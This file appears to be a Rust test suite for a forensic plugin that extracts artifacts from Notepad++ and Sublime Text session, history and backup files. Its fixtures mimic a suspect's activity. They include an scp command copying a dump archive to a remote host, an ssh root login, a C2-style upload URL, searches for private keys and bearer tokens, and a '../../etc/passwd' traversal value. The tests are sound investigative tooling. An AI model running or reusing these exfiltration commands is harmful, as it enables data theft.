use std::{
    io::Write,
    path::PathBuf,
    process::{Command, Stdio},
    sync::atomic::AtomicBool,
};

use martyrdom_editor_sessions::{
    CollectingSink, InputMessage, PLUGIN_ID, ParserConfig, PluginError, parse_input,
    text::MAX_SCRATCH_CONTENT_BYTES,
};
use serde_json::{Map, Value, json};
use tempfile::TempDir;

fn make_input(id: &str, staged_path: PathBuf, source_path: &str) -> InputMessage {
    let mut metadata = Map::new();
    metadata.insert("source_path".into(), json!(source_path));
    InputMessage {
        input_id: id.into(),
        object_id: None,
        staged_path,
        companions: Vec::new(),
        metadata,
    }
}

#[test]
fn parses_notepadpp_session_xml() {
    let dir = TempDir::new().unwrap();
    let path = dir.path().join("session.xml");
    let xml = r#"<?xml version="1.0" encoding="UTF-8" ?>
<NotepadPlus>
    <Session activeView="0">
        <mainView activeIndex="1">
            <File firstVisibleLine="42" xOffset="0" scrollWidth="600" startPos="10" endPos="10" selMode="0" offset="0" wrapCount="1" lang="Python" encoding="4" userReadOnly="no" filename="C:\Users\Alice\Desktop\exfil.py" backupFilePath="C:\Users\Alice\AppData\Roaming\Notepad++\backup\exfil.py@2026-05-01_143022" originalFileLastModifTimestamp="1714573822" startFunc="upload_archive" />
            <File firstVisibleLine="0" lang="Normal Text" encoding="-1" filename="new 1" backupFilePath="C:\Users\Alice\AppData\Roaming\Notepad++\backup\new 1@2026-05-01_151000" originalFileLastModifTimestamp="0" />
        </mainView>
        <subView activeIndex="0">
            <File firstVisibleLine="12" lang="XML" encoding="0" filename="D:\Notes\targets.xml" originalFileLastModifTimestamp="298289408" originalFileLastModifTimestampHigh="31102123" />
        </subView>
    </Session>
</NotepadPlus>"#;
    std::fs::write(&path, xml).unwrap();

    let source = r"C:\Users\Alice\AppData\Roaming\Notepad++\session.xml";
    let input = make_input("npp-sess-1", path, source);
    let mut sink = CollectingSink::default();
    let stats = parse_input(&input, &ParserConfig::default(), &AtomicBool::new(false), &mut sink)
        .unwrap();

    assert_eq!(stats.artifacts, 3);
    assert_eq!(stats.warnings, 0);
    assert_eq!(sink.artifacts.len(), 3);

    let a0 = &sink.artifacts[0];
    assert_eq!(a0.artifact_type, "editor.session_tab");
    assert_eq!(a0.sensitivity, "private");
    assert_eq!(a0.attributes["editor"], "notepad++");
    assert_eq!(a0.attributes["file_path"], r"C:\Users\Alice\Desktop\exfil.py");
    assert_eq!(
        a0.attributes["backup_file_path"],
        r"C:\Users\Alice\AppData\Roaming\Notepad++\backup\exfil.py@2026-05-01_143022"
    );
    assert_eq!(a0.attributes["lang"], "Python");
    assert_eq!(a0.attributes["first_visible_line"], 42);
    assert_eq!(a0.attributes["start_func"], "upload_archive");
    assert_eq!(a0.attributes["encoding"], "4");
    assert_eq!(a0.attributes["view"], "mainView");
    assert_eq!(a0.attributes["user_profile"], "Alice");
    assert_eq!(a0.timestamp.as_deref(), Some("2024-05-01T14:30:22Z"));
    assert_eq!(a0.provenance.parser, PLUGIN_ID);

    let a1 = &sink.artifacts[1];
    assert_eq!(a1.attributes["file_path"], "new 1");
    assert_eq!(a1.timestamp.as_deref(), Some("2026-05-01T15:10:00Z"));

    let a2 = &sink.artifacts[2];
    assert_eq!(a2.attributes["view"], "subView");
    assert_eq!(a2.attributes["file_path"], r"D:\Notes\targets.xml");
    assert!(a2.timestamp.is_some());
}

#[test]
fn parses_notepadpp_config_xml_find_replace_and_recent_files() {
    let dir = TempDir::new().unwrap();
    let path = dir.path().join("config.xml");
    let xml = r#"<?xml version="1.0" encoding="UTF-8" ?>
<NotepadPlus>
    <FindHistory nbMaxFindHistoryPath="10" nbMaxFindHistoryFilter="10" nbMaxFindHistoryFind="10" nbMaxFindHistoryReplace="10">
        <Find name="BEGIN RSA PRIVATE KEY" />
        <Find name="http://10.20.30.40:8080/drop?a=1&amp;b=2" />
        <Replace name="REDACTED_LOCAL_TEST" />
    </FindHistory>
    <History nbMaxFile="10">
        <File filename="C:\Users\Bob\Documents\passwords.txt" />
        <File filename="\\fileserver\finance\payroll_2026.csv" />
    </History>
</NotepadPlus>"#;
    std::fs::write(&path, xml).unwrap();

    let source = r"C:\Users\Bob\AppData\Roaming\Notepad++\config.xml";
    let input = make_input("npp-cfg-1", path, source);
    let mut sink = CollectingSink::default();
    let stats = parse_input(&input, &ParserConfig::default(), &AtomicBool::new(false), &mut sink)
        .unwrap();

    assert_eq!(stats.artifacts, 5);
    let searches: Vec<_> = sink
        .artifacts
        .iter()
        .filter(|a| a.artifact_type == "editor.search_history")
        .collect();
    let recents: Vec<_> = sink
        .artifacts
        .iter()
        .filter(|a| a.artifact_type == "editor.session_tab")
        .collect();

    assert_eq!(searches.len(), 3);
    assert_eq!(searches[0].attributes["entry_type"], "find");
    assert_eq!(searches[0].attributes["query"], "BEGIN RSA PRIVATE KEY");
    assert_eq!(
        searches[1].attributes["query"],
        "http://10.20.30.40:8080/drop?a=1&b=2"
    );
    assert_eq!(searches[2].attributes["entry_type"], "replace");
    assert_eq!(searches[2].attributes["query"], "REDACTED_LOCAL_TEST");

    assert_eq!(recents.len(), 2);
    assert_eq!(recents[0].attributes["file_path"], r"C:\Users\Bob\Documents\passwords.txt");
    assert_eq!(recents[0].attributes["is_recent_history"], true);
    assert_eq!(recents[1].attributes["file_path"], r"\\fileserver\finance\payroll_2026.csv");
}

#[test]
fn recovers_notepadpp_backup_scratch_buffer_and_bounds_at_64kib() {
    let dir = TempDir::new().unwrap();
    let path = dir.path().join("new 1@2026-05-01_143022");
    let content = "ssh root@198.51.100.24 -p 2222\nAPI_URL=https://c2.example.invalid/upload\n";
    std::fs::write(&path, content).unwrap();

    let source = r"C:\Users\Alice\AppData\Roaming\Notepad++\backup\new 1@2026-05-01_143022";
    let input = make_input("npp-bak-1", path, source);
    let mut sink = CollectingSink::default();
    let stats = parse_input(&input, &ParserConfig::default(), &AtomicBool::new(false), &mut sink)
        .unwrap();

    assert_eq!(stats.artifacts, 1);
    assert!(!stats.truncated);
    let a = &sink.artifacts[0];
    assert_eq!(a.artifact_type, "editor.session_tab");
    assert_eq!(a.sensitivity, "private");
    assert_eq!(a.timestamp.as_deref(), Some("2026-05-01T14:30:22Z"));
    assert_eq!(a.attributes["original_name"], "new 1");
    assert_eq!(a.attributes["content"], content);
    assert_eq!(a.attributes["content_truncated"], false);

    // Oversized backup (> 64 KiB) is strictly bounded to 64 KiB.
    let big_path = dir.path().join("notes.txt@2026-05-02_091500");
    let big_bytes = vec![b'A'; MAX_SCRATCH_CONTENT_BYTES + 4096];
    std::fs::write(&big_path, &big_bytes).unwrap();
    let big_source = r"C:\Users\Alice\AppData\Roaming\Notepad++\backup\notes.txt@2026-05-02_091500";
    let mut big_sink = CollectingSink::default();
    let big_stats = parse_input(
        &make_input("npp-bak-2", big_path, big_source),
        &ParserConfig::default(),
        &AtomicBool::new(false),
        &mut big_sink,
    )
    .unwrap();
    assert!(big_stats.truncated);
    assert_eq!(big_sink.artifacts[0].attributes["content_bytes"], MAX_SCRATCH_CONTENT_BYTES);
    assert_eq!(big_sink.artifacts[0].attributes["total_bytes"], MAX_SCRATCH_CONTENT_BYTES + 4096);
    assert_eq!(big_sink.artifacts[0].attributes["content_truncated"], true);
}

#[test]
fn parses_sublime_session_buffers_histories_and_find_state() {
    let dir = TempDir::new().unwrap();
    let path = dir.path().join("Auto Save Session.sublime_session");
    let session_json = json!({
        "folder_history": ["/home/alice/projects/client-a"],
        "windows": [
            {
                "buffers": [
                    {
                        "file": "/home/alice/projects/client-a/deploy.sh",
                        "contents": "#!/bin/bash\nscp dump.tar.gz ops@203.0.113.10:/tmp/\n",
                        "settings": {
                            "syntax": "Packages/ShellScript/Bash.sublime-syntax"
                        }
                    },
                    {
                        "contents": "unsaved scratch pad: wallet seed test phrase",
                        "settings": {
                            "syntax": "Packages/Text/Plain text.tmLanguage",
                            "name": "Scratch"
                        }
                    }
                ],
                "folder_history": ["/home/alice/secret-workspace"],
                "file_history": ["/home/alice/.ssh/config", "/etc/hosts"],
                "find_state": {
                    "find_history": ["Authorization: Bearer", "203.0.113.10"],
                    "replace_history": ["192.0.2.55"]
                }
            }
        ]
    });
    std::fs::write(&path, serde_json::to_vec_pretty(&session_json).unwrap()).unwrap();

    let source = "/home/alice/.config/sublime-text/Local/Auto Save Session.sublime_session";
    let input = make_input("subl-1", path, source);
    let mut sink = CollectingSink::default();
    let stats = parse_input(&input, &ParserConfig::default(), &AtomicBool::new(false), &mut sink)
        .unwrap();

    // 2 buffers + 1 top folder + 1 win folder + 2 file_history + 2 find + 1 replace = 9
    assert_eq!(stats.artifacts, 9);
    let tabs: Vec<_> = sink
        .artifacts
        .iter()
        .filter(|a| a.artifact_type == "editor.session_tab")
        .collect();
    let searches: Vec<_> = sink
        .artifacts
        .iter()
        .filter(|a| a.artifact_type == "editor.search_history")
        .collect();
    assert_eq!(tabs.len(), 6);
    assert_eq!(searches.len(), 3);

    assert_eq!(tabs[0].attributes["editor"], "sublime_text");
    assert_eq!(tabs[0].attributes["file_path"], "/home/alice/projects/client-a/deploy.sh");
    assert_eq!(tabs[0].attributes["syntax"], "Packages/ShellScript/Bash.sublime-syntax");
    assert!(tabs[0].attributes["content"].as_str().unwrap().contains("203.0.113.10"));
    assert_eq!(tabs[1].attributes["tab_name"], "Scratch");
    assert_eq!(tabs[1].attributes["is_unsaved"], true);

    assert_eq!(searches[0].attributes["entry_type"], "find");
    assert_eq!(searches[0].attributes["query"], "Authorization: Bearer");
    assert_eq!(searches[2].attributes["entry_type"], "replace");
    assert_eq!(searches[2].attributes["query"], "192.0.2.55");
}

#[test]
fn rejects_traversal_source_path_and_unknown_config_keys() {
    assert!(matches!(
        ParserConfig::from_json(&json!({"unknown": 1})),
        Err(PluginError::InvalidConfig)
    ));
    let dir = TempDir::new().unwrap();
    let path = dir.path().join("session.xml");
    std::fs::write(&path, "<NotepadPlus><Session/></NotepadPlus>").unwrap();
    let input = make_input("bad-1", path, "../../etc/passwd");
    let mut sink = CollectingSink::default();
    let err = parse_input(&input, &ParserConfig::default(), &AtomicBool::new(false), &mut sink)
        .unwrap_err();
    assert_eq!(err.code(), "INVALID_CONTEXT");
}

#[test]
fn cli_protocol_roundtrip_emits_ready_artifacts_and_complete() {
    let dir = TempDir::new().unwrap();
    let path = dir.path().join("Session.sublime_session");
    let payload = json!({
        "windows": [{
            "buffers": [{"file": "/tmp/notes.md", "contents": "hello"}],
            "find_state": {"find_history": ["needle"], "replace_history": []}
        }]
    });
    std::fs::write(&path, serde_json::to_vec(&payload).unwrap()).unwrap();

    let mut child = Command::new(env!("CARGO_BIN_EXE_martyrdom-editor-sessions"))
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .spawn()
        .unwrap();

    {
        let stdin = child.stdin.as_mut().unwrap();
        writeln!(
            stdin,
            "{}",
            json!({
                "type": "start",
                "protocol": "martyrdom.plugin/v1",
                "run_id": "run-1",
                "config": {}
            })
        )
        .unwrap();
        writeln!(
            stdin,
            "{}",
            json!({
                "type": "input",
                "input_id": "in-1",
                "staged_path": path,
                "metadata": {"source_path": "/Users/alice/Library/Application Support/Sublime Text/Local/Session.sublime_session"}
            })
        )
        .unwrap();
        writeln!(stdin, "{}", json!({"type": "finish"})).unwrap();
    }

    let output = child.wait_with_output().unwrap();
    assert!(output.status.success());
    let stdout = String::from_utf8(output.stdout).unwrap();
    let frames: Vec<Value> = stdout
        .lines()
        .map(|l| serde_json::from_str(l).unwrap())
        .collect();

    assert_eq!(frames[0]["type"], "ready");
    let artifact_frames: Vec<_> = frames.iter().filter(|f| f["type"] == "artifact").collect();
    assert_eq!(artifact_frames.len(), 2);
    let complete = frames.iter().find(|f| f["type"] == "complete").unwrap();
    assert_eq!(complete["input_id"], "in-1");
    assert_eq!(complete["stats"]["artifacts"], 2);
}
